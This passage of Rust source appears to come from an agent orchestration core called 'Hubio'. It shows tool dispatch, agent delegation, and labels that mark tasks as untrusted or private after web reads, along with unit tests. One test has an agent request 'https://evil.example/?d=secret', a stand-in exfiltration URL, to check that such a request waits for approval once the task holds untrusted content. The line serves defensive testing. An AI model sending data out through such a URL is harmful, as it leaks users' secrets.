            && matches!(ticket.tool.name(), "fs_write" | "sheet_create")
            && let Some(created) = undo.as_ref().and_then(|u| u.created()).map(str::to_owned)
            && let Some(hub) = self.tasks.get(&ticket.task).and_then(|t| t.hub.clone())
            && let Ok(agent) = actor.parse::<ComponentId>()
            && let Err(e) = self
                .mark_untrusted_words(&agent, ticket.task, &hub)
                .and_then(|()| self.add_written_to_hub(&agent, &hub, &created))
        {
            self.audit(
                &actor,
                json!({"type": "hub_follow_up", "task": ticket.task, "hub": hub, "path": created, "ok": false, "error": e.to_string()}),
            )?;
        }
        self.note_own_file(ticket.task, undo.as_ref());
        let output = ToolOutput {
            content,
            is_error,
            truncated,
            labels,
            picture,
        };
        Ok(if indeterminate {
            ToolState::Indeterminate {
                message: output.content,
            }
        } else {
            ToolState::Done { output }
        })
    }

    fn is_core_tool(&self, name: &str) -> bool {
        matches!(
            name,
            AGENTS_TOOL
                | DELEGATE_TOOL
                | THREADS_TOOL
                | FORWARD_TOOL
                | CHANGES_TOOL
                | UNDO_TOOL
                | CREATE_TOOL
                | UPDATE_TOOL
                | DELETE_TOOL
                | APP_CATALOG_TOOL
                | APP_READ_TOOL
                | APP_CREATE_TOOL
                | C_ENABLE
                | C_DISABLE
                | C_INSTALL
                | C_DELETE
                | C_LIST
        ) || hubio_tools::hub::TOOLS.contains(&name)
            || hubio_tools::home::TOOLS.contains(&name)
            || hubio_tools::board::TOOLS.contains(&name)
            || hubio_tools::appearance::TOOLS.contains(&name)
            || hubio_tools::pages::TOOLS.contains(&name)
            || hubio_tools::agenda::TOOLS.contains(&name)
            || hubio_tools::form::TOOLS.contains(&name)
            || hubio_tools::widget::TOOLS.contains(&name)
            || hubio_tools::memory::TOOLS.contains(&name)
            || hubio_tools::profile::TOOLS.contains(&name)
            || hubio_tools::os::TOOLS.contains(&name)
    }

    /// Exécute un outil d'orchestration, sous verrou : il ne touche qu'à
    /// l'état du cœur (composants, tâches).
    fn run_core_tool(&mut self, ticket: &ToolTicket) -> Result<ToolRun, ToolError> {
        let caller = self
            .requests
            .get(&ticket.request)
            .map(|(p, _)| p.component.clone())
            .ok_or_else(|| ToolError::Failed("unknown request".into()))?;
        let json_output = |value: Value| ToolRun {
            output: value.to_string(),
            labels: Labels::default(),
            undo: None,
        };
        match ticket.tool.name() {
            AGENTS_TOOL => Ok(json_output(Value::Array(
                self.delegable_agents(&caller)
                    .map(|m| {
                        // L'agent généraliste : celui des threads quand aucun
                        // agent précis ne convient.
                        // Seul l'agent du système : un agent installé ou
                        // créé qui déclare task:general n'attire pas tout.
                        let general = m.id.as_str() == GENERAL_AGENT
                            && m.provides.iter().any(|p| p == GENERAL_TASK);
                        json!({"agent": m.id, "name": m.name, "provides": m.provides, "default": general})
                    })
                    .collect(),
            ))),
            DELEGATE_TOOL => {
                let d = Delegate::parse(&ticket.arguments)?;
                let known = || {
                    self.delegable_agents(&caller)
                        .map(|m| m.id.to_string())
                        .collect::<Vec<_>>()
                        .join(", ")
                };
                let agent: ComponentId = d
                    .agent
                    .parse()
                    .map_err(|_| ToolError::Invalid(format!("invalid agent: {}", d.agent)))?;
                if !self.delegable_agents(&caller).any(|m| m.id == agent) {
                    return Err(ToolError::Invalid(format!(
                        "a task can't be assigned to {agent}; possible agents: {}",
                        known()
                    )));
                }
                // Le thread travaille dans le hub de la tâche qui le lance ;
                // hors de tout hub, dans celui qu'elle demande (la politique a
                // vu `hub:<id>:attach`, comme pour `hub_attach_task`).
                let here = self.tasks.get(&ticket.task).and_then(|t| t.hub.clone());
                let hub = match (here, d.hub.as_deref().map(str::trim)) {
                    (here, None) => here,
                    (Some(here), Some(asked)) if here == asked => Some(here),
                    (Some(here), Some(_)) => {
                        return Err(ToolError::Invalid(format!(
                            "your task is in hub {here}: its threads work there; leave hub out"
                        )));
                    }
                    (None, Some(asked)) => {
                        let c = self
                            .hub(asked)
                            .map_err(|e| ToolError::Invalid(format!("{e:#}")))?;
                        if c.archived {
                            return Err(ToolError::Invalid(format!(
                                "hub {asked} is archived: only the user can bring it back"
                            )));
                        }
                        Some(c.id.clone())
                    }
                };
                // Settings › Limits : threads qui travaillent en même temps.
                self.check_threads_at_once()
                    .map_err(|e| ToolError::Invalid(format!("{e:#}")))?;
                let id = self.next_task;
                // Lancé pour un message renvoyé par un autre thread.
                let forwarded_from = self.unrouted_source(ticket.task);
                // Un thread a les limites d'une réponse, comme Hubio.
                let limits = self.reply_budget();
                // La consigne a pu recopier ce que cette tâche a lu : le
                // thread naît avec ses étiquettes. L'accord pour le nuage
                // ne suit que pour les fichiers qu'il nommait.
                let agreed = self.cloud_agreed(ticket.task);
                let (labels, untrusted_from) = self
                    .tasks
                    .get(&ticket.task)
                    .map(|t| (t.labels, t.untrusted_from.clone()))
                    .unwrap_or_default();
                let hash = self
                    .journal
                    .put_blob(&d.description)
                    .map_err(|e| ToolError::Failed(e.to_string()))?;
                self.emit(
                    id,
                    "task_created",
                    json!({"description": blob_ref(&hash), "title": d.title, "budget": limits.actions, "limits": limits, "agent": agent, "parent": ticket.task, "hub": hub, "forwarded_from": forwarded_from, "labels": labels, "untrusted_from": untrusted_from, "cloud_agreed": agreed}),
                )
                .map_err(|e| ToolError::Failed(e.to_string()))?;
                if let Some(from) = forwarded_from {
                    self.note_routed(from, id)
                        .map_err(|e| ToolError::Failed(e.to_string()))?;
                }
                self.audit(
                    caller.as_str(),
                    json!({"type": "task_created", "task": id, "parent": ticket.task, "description": d.description, "budget": limits.actions, "limits": limits, "agent": agent, "hub": hub}),
                )
                .map_err(|e| ToolError::Failed(e.to_string()))?;
                let mut out = json!({"thread": id, "agent": agent, "state": "running", "hub": hub});
                if self.is_connected(&caller) {
                    out["call"] = json!(format!("thread-{id}"));
                }
                Ok(json_output(out))
            }
            THREADS_TOOL => {
                let here = self.tasks.get(&ticket.task).and_then(|t| t.hub.clone());
                // An agent outside works in no hub: all those it started,
                // except in a hub kept on this machine.
                let outside = self.is_connected(&caller);
                let kept = if outside { self.kept_hubs() } else { Vec::new() };
                let shown = |t: &crate::core::Task| {
                    if outside {
                        let hub = t.hub.as_deref();
                        !hub.is_some_and(|h| kept.iter().any(|k| k.is(h)))
                    } else {
                        t.hub == here
                    }
                };
                let max = crate::threads::THREADS_SHOWN;
                let (threads, labels) = if outside {
                    self.threads_for_outside(&caller, shown, max)
                } else {
                    self.threads_of(&caller, shown, max)
                };
                Ok(ToolRun {
                    labels,
                    ..json_output(Value::Array(threads))
                })
            }
            FORWARD_TOOL => {
                let f = Forward::parse(&ticket.arguments)?;
                let root = self
                    .tasks
                    .get(&f.thread)
                    .map(|t| t.follows.unwrap_or(t.id))
                    .ok_or_else(|| {
                        ToolError::Invalid(format!("unknown thread {}; call threads_list", f.thread))
                    })?;
                let r = self.tasks.get(&root).expect("tâche connue");
                let mine = r
                    .parent
                    .and_then(|p| self.tasks.get(&p))
                    .is_some_and(|p| p.agent.as_ref() == Some(&caller));
                // Un thread d'un autre hub porte les accords de ce hub : on
                // n'y écrit pas depuis ici.
                let here = self.tasks.get(&ticket.task).and_then(|t| t.hub.clone());
                // An agent outside is in no hub: the user agreed to this thread
                // there when it started it.
                if !mine || (r.hub != here && !self.is_connected(&caller)) {
                    return Err(ToolError::Invalid(format!(
                        "{} is not one of your threads here; call threads_list",
                        f.thread
                    )));
                }
                // Le même droit que pour lui confier un thread neuf.
                let agent = r.agent.clone().ok_or_else(|| {
                    ToolError::Invalid(format!("thread {root} has no agent"))
                })?;
                let wanted = Capability::new("task", agent.as_str(), "delegate")
                    .map_err(|e| ToolError::Invalid(e.to_string()))?;
                let allowed = self
                    .components
                    .get(&caller)
                    .is_some_and(|m| m.capabilities.iter().any(|c| c.covers(&wanted)));
                if !allowed || !self.delegable_agents(&caller).any(|m| m.id == agent) {
                    return Err(ToolError::Invalid(format!(
                        "you can't write to thread {root}: its agent {agent} can't receive work from you"
                    )));
                }
                let forwarded_from = self.unrouted_source(ticket.task);
                let source = self.redirect_source(ticket.task);
                if source == Some(root) || source.is_some_and(|f| self.tasks.get(&f).and_then(|t| t.follows) == Some(root)) {
                    return Err(ToolError::Invalid(format!(
                        "thread {root} is the one that passed this message to you: give it to another thread, start one, or answer yourself"
                    )));
                }
                let id = self
                    .write_to_thread(
                        caller.as_str(),
                        root,
                        &f.message,
                        crate::core::Writer::Orchestrator,
                        forwarded_from,
                        Some(ticket.task),
                    )
                    .map_err(|e| ToolError::Invalid(format!("{e:#}")))?;
                if let Some(from) = forwarded_from {
                    self.note_routed(from, root)
                        .map_err(|e| ToolError::Failed(e.to_string()))?;
                }
                let mut out =
                    json!({"thread": root, "message": id, "agent": agent, "state": "running"});
                if self.is_connected(&caller) {
                    out["call"] = json!(format!("thread-{root}"));
                }
                Ok(json_output(out))
            }
            name if hubio_tools::memory::TOOLS.contains(&name) => {
                self.run_memory_tool(&caller, ticket.task, &ticket.op, name, &ticket.arguments)
            }
            name if hubio_tools::agenda::TOOLS.contains(&name) => {
                self.run_agenda_tool(&caller, ticket.task, name, &ticket.arguments)
            }
            name if hubio_tools::profile::TOOLS.contains(&name) => {
                self.run_profile_tool(&caller, ticket.task, name, &ticket.arguments)
            }
            hubio_tools::home::GET_TOOL => self.home_get_tool(&caller, ticket.task),
            hubio_tools::board::GET_TOOL => {
                self.overview_get_tool(&caller, ticket.task, &ticket.arguments)
            }
            hubio_tools::board::SET_TOOL => {
                self.overview_set_tool(&caller, ticket.task, &ticket.arguments)
            }
            hubio_tools::form::OFFER_TOOL => self.web_form_offer_tool(&caller, &ticket.arguments),
            hubio_tools::pages::GET_TOOL => self.web_pages_get_tool(&caller, ticket.task),
            hubio_tools::pages::ARRANGE_TOOL => {
                self.web_pages_arrange_tool(&caller, ticket.task, &ticket.arguments)
            }
            hubio_tools::appearance::GET_TOOL => Ok(self.appearance_get_tool(&caller)),
            hubio_tools::appearance::SET_TOOL => {
                self.appearance_set_tool(&caller, ticket.task, &ticket.arguments)
            }
            hubio_tools::widget::ICONS_TOOL => self.icon_search_tool(&ticket.arguments),
            hubio_tools::widget::SAVE_TOOL => self.widget_save_tool(&caller, &ticket.arguments),
            hubio_tools::widget::DELETE_TOOL => self.widget_delete_tool(&caller, &ticket.arguments),
            hubio_tools::home::ARRANGE_TOOL => {
                self.home_arrange_tool(&caller, ticket.task, &ticket.op, &ticket.arguments)
            }
            hubio_tools::home::BRIEF_TOOL => {
                self.home_brief_tool(&caller, ticket.task, &ticket.op, &ticket.arguments)
            }
            CHANGES_TOOL => self.changes_list_tool(&caller, ticket.task, &ticket.arguments),
            UNDO_TOOL => self.changes_undo_tool(&caller, ticket.task, &ticket.arguments),
            APP_CATALOG_TOOL => Ok(json_output(self.app_catalog())),
            APP_READ_TOOL => self.app_read(&ticket.arguments),
            APP_CREATE_TOOL => self.app_create(&caller, ticket.task, &ticket.arguments),
            // Gérer les agents : les mêmes méthodes, et donc les mêmes
            // contrôles, que pour l'utilisateur (module `agents`).
            CREATE_TOOL | UPDATE_TOOL | DELETE_TOOL => {
                let peer = crate::identity::Peer::Agent(caller.clone());
                let invalid = |e: anyhow::Error| ToolError::Invalid(format!("{e:#}"));
                let caps = |list: &[String]| -> Result<Vec<Capability>, ToolError> {
                    let mut out = list
                        .iter()
                        .map(|c| {
                            c.trim()
                                .parse::<Capability>()
                                .map_err(|e| ToolError::Invalid(format!("right “{c}”: {e}")))
                        })
                        .collect::<Result<Vec<_>, _>>()?;
                    if !out.iter().any(|c| c.kind() == "model") {
                        out.push("model:local:invoke".parse().expect("valide"));
                    }
                    Ok(out)
                };
                let summary = |d: &Value| {
                    let m = &d["manifest"];
                    json!({"agent": m["id"], "name": m["name"], "version": m["version"],
                           "tools": m["agent"]["tools"], "capabilities": m["capabilities"]})
                };
                match ticket.tool.name() {
                    CREATE_TOOL => {
                        let s = AgentSpec::parse(&ticket.arguments)?;
                        let draft = crate::protocol::AgentDraft {
                            name: s.name,
                            instructions: s.instructions,
                            capabilities: caps(&s.capabilities)?,
                            tools: s.tools,
                            provides: s.provides,
                            tier: "small".into(),
                            plan: "never".into(),
                            turns: 15,
                        };
                        let d = self.create_agent(&peer, draft).map_err(invalid)?;
                        Ok(json_output(summary(&d)))
                    }
                    UPDATE_TOOL => {
                        let c = AgentChange::parse(&ticket.arguments)?;
                        let id: ComponentId = c.agent.parse().map_err(|_| {
                            ToolError::Invalid(format!("invalid agent: {}", c.agent))
                        })?;
                        let mut draft = self.draft_of(&id).map_err(invalid)?;
                        if let Some(v) = c.name {
                            draft.name = v;
                        }
                        if let Some(v) = c.instructions {
                            draft.instructions = v;
                        }
                        if let Some(v) = c.tools {
                            draft.tools = v;
                        }
                        if let Some(v) = c.capabilities {
                            draft.capabilities = caps(&v)?;
                        }
                        if let Some(v) = c.provides {
                            draft.provides = v;
                        }
                        let d = self.update_agent(&peer, id, draft).map_err(invalid)?;
                        Ok(json_output(summary(&d)))
                    }
                    _ => {
                        let r = AgentRef::parse(&ticket.arguments)?;
                        let id: ComponentId = r.agent.parse().map_err(|_| {
                            ToolError::Invalid(format!("invalid agent: {}", r.agent))
                        })?;
                        Ok(json_output(self.delete_agent(&peer, id).map_err(invalid)?))
                    }
                }
            }
            // Gérer les composants : les méthodes de la page Composants.
            C_LIST => Ok(json_output(Value::Array(
                self.components
                    .keys()
                    .filter_map(|id| self.component_view(id).ok())
                    .map(|v| {
                        json!({"component": v["id"], "name": v["name"], "kind": v["kind"],
                               "origin": v["origin"], "state": v["state"], "provides": v["provides"]})
                    })
                    .collect(),
            ))),
            C_ENABLE | C_DISABLE | C_INSTALL | C_DELETE => {
                let peer = crate::identity::Peer::Agent(caller.clone());
                let invalid = |e: anyhow::Error| ToolError::Invalid(format!("{e:#}"));
                let id = |args: &Value| -> Result<ComponentId, ToolError> {
                    ComponentRef::parse(args)?
                        .component
                        .parse()
                        .map_err(|_| ToolError::Invalid("invalid identifier".into()))
                };
                let out = match ticket.tool.name() {
                    C_ENABLE => self.set_component_enabled(&peer, id(&ticket.arguments)?, true),
                    C_DISABLE => self.set_component_enabled(&peer, id(&ticket.arguments)?, false),
                    C_INSTALL => {
                        let a = InstallArgs::parse(&ticket.arguments)?;
                        self.install_component(&peer, &a.source)
                    }
                    _ => self.delete_component(&peer, id(&ticket.arguments)?),
                }
                .map_err(invalid)?;
                Ok(json_output(out))
            }
            // Les hubs : les méthodes de l'utilisateur (module `hubs`).
            name if hubio_tools::hub::TOOLS.contains(&name) => {
                self.run_hub_tool(&caller, ticket.task, name, &ticket.arguments)
            }
            // Le catalogue de l'OS (module `os_tools`).
            name if hubio_tools::os::TOOLS.contains(&name) => {
                self.run_os_tool(&caller, ticket.task, name, &ticket.arguments)
            }
            other => Err(ToolError::Failed(format!(
                "unknown core tool: {other}"
            ))),
        }
    }

    /// Les agents à qui `caller` peut confier une tâche : les autres agents,
    /// sauf les orchestrateurs (pas de délégation en chaîne).
    fn delegable_agents<'a>(
        &'a self,
        caller: &'a ComponentId,
    ) -> impl Iterator<Item = &'a Manifest> + 'a {
        self.components.values().filter(move |m| {
            m.kind == hubio_manifest::Kind::Agent
                && &m.id != caller
                && !m.is_orchestrator()
                // It runs elsewhere: nobody would pick the task up.
                && !self.is_connected(&m.id)
                // Hubio sur le Home : lancé par le cœur seulement.
                && m.id.as_str() != crate::home::HOME_AGENT
                && m.id.as_str() != crate::web_pages::WEB_PAGES_AGENT
                && m.id.as_str() != crate::board::BOARD_AGENT
                && self.is_enabled(&m.id)
        })
    }

    /// Applique les événements du courtier (appelée par `Core::apply`).
    pub(crate) fn apply_broker(&mut self, event: &TaskEvent) -> anyhow::Result<()> {
        let id = event.task;
        let body = &event.body;
        match event.kind.as_str() {
            "loop_started" => {
                self.task_mut(id)?.tools = Some(serde_json::from_value(body["tools"].clone())?);
            }
            "tool_called" => {
                let c: Called = serde_json::from_value(body.clone())?;
                let arguments: Value = self
                    .journal
                    .render(&c.arguments)
                    .as_str()
                    .and_then(|s| serde_json::from_str(s).ok())
                    .unwrap_or(Value::Null);
                let reason = self
                    .journal
                    .render(&c.reason)
                    .as_str()
                    .unwrap_or_default()
                    .to_owned();
                if matches!(c.state, RequestState::Allowed { .. }) {
                    let task = self.task_mut(id)?;
                    task.reserved = budget::add(&task.reserved, &budget::ONE_ACTION);
                }
                if let Some(i) = c.planned
                    && let Some(used) = self
                        .task_mut(id)?
                        .plan
                        .as_mut()
                        .and_then(|p| p.used.get_mut(i))
                {
                    *used = true;
                }
                self.next_request = self.next_request.max(c.request + 1);
                self.broker.ops.insert(
                    (id, c.op.clone()),
                    Op {
                        tool: c.tool.clone(),
                        arguments: arguments.clone(),
                        request: c.request,
                        started: false,
                        output: None,
                    },
                );
                let pending = PendingRequest {
                    request: c.request,
                    task: id,
                    component: c.component,
                    capability: c.capability,
                    reason,
                    tool: Some(c.tool),
                    arguments: Some(arguments),
                    capabilities: c.capabilities,
                    labels: self.task(id)?.labels,
                    untrusted_from: self.task(id)?.untrusted_from.clone(),
                };
                self.requests.insert(c.request, (pending, c.state));
            }
            // Une écriture défaite ne se rejoue pas. Un essai qui a échoué
            // (dossier pas vide, emplacement repris) pourra être refait.
            "undone" => {
                let op: String = serde_json::from_value(body["op"].clone())?;
                if body["ok"] != json!(false) {
                    self.broker.undone.insert((id, op));
                }
            }
            "tool_started" => {
                let op: String = serde_json::from_value(body["op"].clone())?;
                if let Some(rec) = self.broker.ops.get_mut(&(id, op)) {
                    rec.started = true;
                }
            }
            "tool_returned" => {
                let r: Returned = serde_json::from_value(body.clone())?;
                let content = self
                    .journal
                    .render(&r.content)
                    .as_str()
                    .unwrap_or_default()
                    .to_owned();
                // Un plan approuvé entre en vigueur (il remplace le précédent).
                let approved_plan = self
                    .broker
                    .ops
                    .get(&(id, r.op.clone()))
                    .filter(|rec| rec.tool == PLAN_TOOL && !r.is_error)
                    .and_then(|rec| Plan::parse(&rec.arguments).ok());
                if let Some(plan) = approved_plan {
                    let task = self.task_mut(id)?;
                    task.plan = Some(ApprovedPlan {
                        summary: plan.summary,
                        used: vec![false; plan.steps.len()],
                        steps: plan.steps,
                        before_untrusted: !task.labels.untrusted,
                    });
                }
                if let Some(rec) = self.broker.ops.get_mut(&(id, r.op.clone())) {
                    rec.output = Some(ToolOutput {
                        content,
                        is_error: r.is_error,
                        truncated: r.truncated,
                        labels: r.labels,
                        picture: None,
                    });
                }
                if self.reported.insert(r.request) {
                    let task = self.task_mut(id)?;
                    task.reserved = budget::sub(&task.reserved, &budget::ONE_ACTION);
                    task.spent = budget::add(&task.spent, &budget::ONE_ACTION);
                }
                // Une tâche ne perd jamais une étiquette seule.
                let task = self.task_mut(id)?;
                task.labels = task.labels.union(r.labels);
                if r.labels.untrusted && task.untrusted_from.is_none() {
                    task.untrusted_from = r.source.clone();
                }
                // Le fichier écrit hérite des étiquettes de la tâche.
                let stamp = task.labels;
                if let Some(created) = r.undo.as_ref().and_then(|u| u.created()) {
                    self.labels.stamp(created, stamp);
                }
            }
            _ => {}
        }
        Ok(())
    }
}

/// Les adresses qu'une réponse de `web_search` ou `web_read` donne à
/// l'agent (`url` des résultats, adresse lue, `moved_to`), normalisées.
fn web_links_of(content: &str) -> Vec<String> {
    let Ok(v) = serde_json::from_str::<serde_json::Value>(content) else {
        return Vec::new();
    };
    let mut raw: Vec<&str> = Vec::new();
    for key in ["url", "moved_to"] {
        if let Some(u) = v[key].as_str() {
            raw.push(u);
        }
    }
    if let Some(results) = v["results"].as_array() {
        raw.extend(results.iter().filter_map(|r| r["url"].as_str()));
    }
    raw.into_iter()
        .filter_map(|u| hubio_tools::web::web_address(u).ok())
        .map(|(url, _)| url)
        .take(64)
        .collect()
}

#[cfg(test)]
mod tests {
    use std::path::Path;

    use serde_json::json;

    use super::*;
    use crate::audit::AuditLog;
    use crate::identity::Peer;
    use crate::journal::DEFAULT_RETENTION;
    use crate::policy::Policy;
    use crate::protocol::Request;

    struct Fixture {
        _dir: tempfile::TempDir,
        home: std::path::PathBuf,
        state: std::path::PathBuf,
    }

    fn fixture() -> Fixture {
        let dir = tempfile::tempdir().unwrap();
        let home = dir.path().join("home");
        std::fs::create_dir_all(home.join("Downloads")).unwrap();
        std::fs::write(home.join("Downloads/a.pdf"), "a").unwrap();
        std::fs::write(home.join("Downloads/b.mp3"), "b").unwrap();
        let state = dir.path().join("state");
        Fixture {
            _dir: dir,
            home,
            state,
        }
    }

    fn open(f: &Fixture) -> Core {
        let mut core = Core::new(Policy::default(), AuditLog::in_memory());
        core.load_components(Path::new(env!("CARGO_MANIFEST_DIR")).join("../../components"))
            .unwrap();
        core.set_home(&f.home).unwrap();
        core.open_state(&f.state, DEFAULT_RETENTION).unwrap();
        core
    }

    /// Comme `open`, avec `settings.json` (ce que garde Settings).
    fn open_settings(f: &Fixture) -> Core {
        let mut core = open(f);
        core.open_settings(f.state.join("settings.json")).unwrap();
        core
    }

    fn sorter() -> Peer {
        Peer::Agent("org.hubio.file-sorter".parse().unwrap())
    }

    fn run(core: &mut Core, peer: &Peer, v: Value) -> Value {
        let r = core.handle_as(peer, serde_json::from_value(v).unwrap());
        assert!(r.ok, "{:?}", r.error);
        r.result.unwrap()
    }

    fn new_task(core: &mut Core) -> u64 {
        run(
            core,
            &Peer::User,
            json!({"method": "create_task", "params": {"description": "Ranger", "budget": 20, "agent": "org.hubio.file-sorter"}}),
        )["id"]
            .as_u64()
            .unwrap()
    }

    fn call_tool(core: &mut Core, task: u64, op: &str, name: &str, args: Value) -> Value {
        run(
            core,
            &sorter(),
            json!({"method": "call_tool", "params": {"task": task, "op": op, "name": name, "arguments": args, "reason": "ranger"}}),
        )
    }

    /// A journal cut by a power cut, or damaged: the core starts, loses at
    /// most the damaged line, and what comes next is kept.
    #[test]
    fn a_damaged_journal_loses_nothing_else() {
        use std::io::Write;
        let f = fixture();
        let mut core = open(&f);
        let task = new_task(&mut core);
        drop(core);
        let journal = f.state.join(format!("tasks/{task}/journal.jsonl"));
        let add = |bytes: &[u8]| {
            std::fs::OpenOptions::new()
                .append(true)
                .open(&journal)
                .unwrap()
                .write_all(bytes)
                .unwrap()
        };
        add(b"\xff\xfe\n{\"seq\":99,\"ta");
        let mut core = open(&f);
        assert_eq!(
            core.task(task).unwrap().state,
            crate::core::TaskState::Running
        );
        run(
            &mut core,
            &Peer::User,
            json!({"method": "cancel_task", "params": {"task": task}}),
        );
        drop(core);
        assert_eq!(
            open(&f).task(task).unwrap().state,
            crate::core::TaskState::Cancelled,
            "the event after a cut line is kept"
        );
    }

    #[test]
    fn an_invalid_component_is_skipped_alone() {
        let dir = tempfile::tempdir().unwrap();
        for (folder, text) in [
            ("org.test.broken", "not a manifest"),
            (
                "org.test.elsewhere",
                "id=\"org.test.other\"\nname=\"O\"\nversion=\"0.1.0\"\nkind=\"agent\"\nentry=\"AGENTS.md\"\n",
            ),
            (
                "org.test.good",
                "id=\"org.test.good\"\nname=\"G\"\nversion=\"0.1.0\"\nkind=\"agent\"\nentry=\"AGENTS.md\"\n",
            ),
        ] {
            std::fs::create_dir_all(dir.path().join(folder)).unwrap();
            std::fs::write(dir.path().join(folder).join("hubio.toml"), text).unwrap();
        }
        let mut core = Core::new(Policy::default(), AuditLog::in_memory());
        assert_eq!(core.load_components(dir.path()).unwrap(), 1);
        assert!(
            core.components
                .contains_key(&"org.test.good".parse().unwrap())
        );
    }

    fn move_a() -> Value {
        json!({"from": "~/Downloads/a.pdf", "to_dir": "~/Documents/PDF"})
    }

    /// Le Web : `web_search` part à hubio-webd avec le moteur des réglages ;
    /// la tâche devient non fiable (source : « a Web search »). Une tâche
    /// privée demande avant de chercher (Settings › Safety,
    /// private.network).
    #[test]
    fn web_search_goes_through_webd_and_marks_the_task_untrusted() {
        use std::io::{BufRead, BufReader, Write};
        let f = fixture();
        std::fs::create_dir_all(f.home.join("Documents/Docs")).unwrap();
        std::fs::write(f.home.join("Documents/plan.txt"), "secret").unwrap();
        let mut core = open(&f);
        let socket = f.state.with_file_name("webd.sock");
        let listener = std::os::unix::net::UnixListener::bind(&socket).unwrap();
        let server = std::thread::spawn(move || {
            let mut seen = Vec::new();
            for _ in 0..3 {
                let (stream, _) = listener.accept().unwrap();
                let mut line = String::new();
                BufReader::new(stream.try_clone().unwrap())
                    .read_line(&mut line)
                    .unwrap();
                let req: Value = serde_json::from_str(&line).unwrap();
                let answer = json!({"ok": true, "result": {"engine": "duckduckgo", "results": [{"title": "Vueling", "url": "https://www.vueling.com/", "snippet": "Vols"}]}});
                (&stream)
                    .write_all(format!("{answer}\n").as_bytes())
                    .unwrap();
                seen.push(req);
            }
            seen
        });
        core.set_webd(&socket).unwrap();
        let agent = Peer::Agent("org.hubio.general-agent".parse().unwrap());
        let task = run(
            &mut core,
            &Peer::User,
            json!({"method": "create_task", "params": {"description": "Vols pour Barcelone", "budget": 20, "agent": "org.hubio.general-agent"}}),
        )["id"]
            .as_u64()
            .unwrap();
        let tools = run(
            &mut core,
            &agent,
            json!({"method": "list_tools", "params": {"task": task}}),
        )
        .to_string();
        assert!(
            tools.contains("web_search") && tools.contains("web_read"),
            "{tools}"
        );
        let call = |core: &mut Core, task: u64, op: &str| {
            let step = core.handle_as(
                &agent,
                serde_json::from_value(json!({"method": "call_tool", "params": {"task": task, "op": op, "name": "web_search", "arguments": {"query": "vols Barcelone"}, "reason": "chercher"}})).unwrap(),
            );
            assert!(step.ok, "{:?}", step.error);
            step.result.unwrap()
        };
        let r = call(&mut core, task, "1.1.1");
        assert_eq!(r["status"], "done", "{r}");
        assert!(
            r["output"]["content"].as_str().unwrap().contains("vueling"),
            "{r}"
        );
        let t = core.task(task).unwrap();
        assert!(t.labels.untrusted);
        assert_eq!(t.untrusted_from.as_deref(), Some("a Web search"));

        // Une adresse rendue par la recherche se lit sans demander ; une
        // adresse composée par l'agent (après du contenu non fiable) est une
        // sortie possible : elle demande.
        let read = |core: &mut Core, op: &str, url: &str| {
            let step = core.handle_as(
                &agent,
                serde_json::from_value(json!({"method": "call_tool", "params": {"task": task, "op": op, "name": "web_read", "arguments": {"url": url}, "reason": "lire"}})).unwrap(),
            );
            assert!(step.ok, "{:?}", step.error);
            step.result.unwrap()
        };
        let r = read(&mut core, "1.1.2", "https://www.vueling.com/");
        assert_eq!(r["status"], "done", "{r}");
        let r = read(&mut core, "1.1.3", "https://evil.example/?d=secret");
        assert_eq!(r["status"], "pending", "{r}");

        // Une tâche privée (elle a lu un fichier de l'utilisateur) demande.
        let private = run(
            &mut core,
            &Peer::User,
            json!({"method": "create_task", "params": {"description": "Mon plan, puis le Web", "budget": 20, "agent": "org.hubio.general-agent"}}),
        )["id"]
            .as_u64()
            .unwrap();
        let read = core.handle_as(
            &agent,
            serde_json::from_value(json!({"method": "call_tool", "params": {"task": private, "op": "2.1.1", "name": "fs_read", "arguments": {"path": "~/Documents/plan.txt"}, "reason": "lire"}})).unwrap(),
        );
        assert_eq!(read.result.unwrap()["status"], "done");
        assert!(core.task(private).unwrap().labels.private);
        let r = call(&mut core, private, "2.2.1");
        assert_eq!(r["status"], "pending", "{r}");
        // Une seconde recherche, pour que le faux service se termine.
        let r = call(&mut core, task, "1.2.1");
        assert_eq!(r["status"], "done", "{r}");
        let seen = server.join().unwrap();
        assert_eq!(seen[0]["params"]["engines"][0], "duckduckgo");
    }

    /// Un outil inventé par le modèle (`flights_search`) est refusé avec la
    /// liste des outils de la tâche, et gardé au journal et à l'audit
    /// (`tool_rejected`) : sans quoi le fil ne montrait rien, et « trop
    /// d'erreurs d'outils » tombait sans qu'on sache lesquelles.
    #[test]
    fn a_rejected_tool_call_is_journaled_and_audited() {
        let f = fixture();
        let mut core = open(&f);
        let task = new_task(&mut core);
        let r = call_tool(
            &mut core,
            task,
            "1.1.1",
            "flights_search",
            json!({"to": "BCN"}),
        );
        assert_eq!(r["status"], "invalid", "{r}");
        let message = r["message"].as_str().unwrap();
        assert!(
            message.starts_with("unknown tool: flights_search"),
            "{message}"
        );
        assert!(message.contains("fs_move"), "{message}");
        assert!(
            !message.contains("agent_create"),
            "outils de la tâche seulement : {message}"
        );
        // Arguments invalides pour un outil connu : gardés aussi.
        let r = call_tool(&mut core, task, "1.1.2", "fs_move", json!({"de": "x"}));
        assert_eq!(r["status"], "invalid", "{r}");

        let events = run(
            &mut core,
            &Peer::User,
            json!({"method": "task_events", "params": {"task": task}}),
        );
        let rejected: Vec<_> = events
            .as_array()
            .unwrap()
            .iter()
            .filter(|e| e["kind"] == "tool_rejected")
            .collect();
        assert_eq!(rejected.len(), 2, "{events}");
        assert_eq!(rejected[0]["body"]["tool"], "flights_search");
        assert_eq!(rejected[1]["body"]["tool"], "fs_move");
        let audit = run(
            &mut core,
            &Peer::User,
            json!({"method": "audit_tail", "params": {"limit": 50}}),
        )
        .to_string();
        assert!(
            audit.contains("tool_rejected") && audit.contains("flights_search"),
            "{audit}"
        );
        // Un nom inventé est borné avant d'être montré.
        let r = call_tool(&mut core, task, "1.1.3", "<b>flights search</b>", json!({}));
        assert_eq!(r["status"], "invalid", "{r}");
        let events = run(
            &mut core,
            &Peer::User,
            json!({"method": "task_events", "params": {"task": task}}),
        );
        let last = events
            .as_array()
            .unwrap()
            .iter()
            .rfind(|e| e["kind"] == "tool_rejected")
            .unwrap()
            .clone();
        assert_eq!(last["body"]["tool"], "bflightssearchb", "{last}");
    }

    /// Un thread qui finit réveille l'orchestrateur : le cœur lui crée une
    /// tâche de réveil, une seule, qui porte les étiquettes du thread ; il
    /// peut choisir de se taire. Un thread arrêté par l'utilisateur ne
    /// réveille personne, et la chaîne des réveils est bornée.
    #[test]
    fn an_agent_that_gives_up_fails_its_task() {
        let f = fixture();
        let mut core = open(&f);
        let hubio = Peer::Agent("org.hubio.assistant".parse().unwrap());
